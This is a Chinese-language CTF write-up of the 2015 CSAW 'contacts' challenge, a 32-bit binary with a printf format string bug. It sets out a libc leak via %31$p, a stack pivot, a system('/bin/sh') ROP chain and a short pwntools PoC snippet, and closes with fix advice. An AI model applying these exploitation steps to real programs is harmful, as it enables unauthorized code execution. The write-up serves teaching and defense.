# 2015-CSAW-contacts 格式化字符串漏洞分析报告

## 1. 执行摘要

| 项目 | 详情 |
|------|------|
| 目标程序 | contacts |
| 架构 | i386 (32位) |
| 漏洞类型 | 格式化字符串漏洞 + 栈迁移 |
| 安全保护 | Partial RELRO, Canary, NX, No PIE |
| 危害等级 | 高危 |
| 利用难度 | 中等 |

## 2. 漏洞概述

### 2.1 漏洞描述

程序是一个联系人管理系统，在创建联系人功能中，用户输入的描述信息(description)被直接传递给`printf`函数作为格式字符串，导致格式化字符串漏洞。

### 2.2 漏洞位置

```c
// 伪代码
void createcontact() {
    // ...
    printf(description);  // 漏洞点: 用户输入直接作为格式字符串
    // ...
}
```

### 2.3 漏洞成因

程序未对用户输入进行过滤，直接将用户可控的数据作为`printf`的格式字符串参数，违反了CWE-134: 使用外部可控的格式字符串。

## 3. 安全保护分析

| 保护机制 | 状态 | 影响 |
|---------|------|------|
| RELRO | Partial | GOT表可写，可劫持函数 |
| Stack Canary | 启用 | 无法直接覆盖返回地址 |
| NX | 启用 | 无法执行栈上代码 |
| PIE | 未启用 | 程序地址固定 |

由于启用了Stack Canary，无法直接覆盖返回地址，需要使用栈迁移技术。

## 4. 漏洞利用分析

### 4.1 利用策略

1. **泄露libc地址**: 使用`%31$p`泄露栈上的`__libc_start_main_ret`地址
2. **确定libc版本**: 使用LibcSearcher确定libc版本
3. **计算目标地址**: 计算system和/bin/sh地址
4. **泄露栈地址**: 使用`%6$p`和`%11$p`泄露栈和堆地址
5. **构造ROP链**: 在description中布置ROP链
6. **栈迁移**: 修改EBP指向ROP链区域
7. **触发利用**: 退出时执行ROP链

### 4.2 关键偏移

| 偏移 | 内容 | 用途 |
|------|------|------|
| 6 | saved_ebp | 栈迁移目标 |
| 11 | description缓冲区 | ROP链存储位置 |
| 31 | __libc_start_main_ret | libc地址泄露 |

### 4.3 ROP链布局

```
+------------------+
| system_addr      | <- 调用system
+------------------+
| "bbbb" (填充)    |
+------------------+
| binsh_addr       | <- /bin/sh参数
+------------------+
```

## 5. 漏洞验证

### 5.1 PoC

```python
# 泄露libc地址
payload = '%31$paaaa'
createcontact('1111', '1111', '111', payload)
printcontact()
libc_start_main_ret = int(sh.recvuntil('aaaa', drop=True), 16)

# 构造ROP链并泄露栈地址
payload = flat([system_addr, 'bbbb', binsh_addr, '%6$p%11$pcccc'])
createcontact('2222', '2222', '222', payload)
```

### 5.2 预期结果

成功获取shell，可以执行任意命令。

## 6. 影响范围

- 可以泄露任意内存地址内容
- 可以修改任意内存地址内容(在可写范围内)
- 可以执行任意代码，获取系统控制权

## 7. 修复建议

### 7.1 代码修复

```c
// 修复前
printf(description);

// 修复后
printf("%s", description);
```

### 7.2 编译选项

```bash
# 启用Full RELRO
gcc -Wl,-z,relro,-z,now -o contacts contacts.c

# 启用Stack Canary (已启用)
gcc -fstack-protector-strong -o contacts contacts.c
```

### 7.3 输入验证

对用户输入进行严格过滤，禁止`%`字符或限制输入长度。

## 8. 参考资料

- [CWE-134: Use of Externally-Controlled Format String](https://cwe.mitre.org/data/definitions/134.html)
- [Format String Attack - OWASP](https://owasp.org/www-community/attacks/Format_string_attack)
- [CTF-Wiki: Format String](https://ctf-wiki.org/pwn/linux/user-mode/fmtstr/)
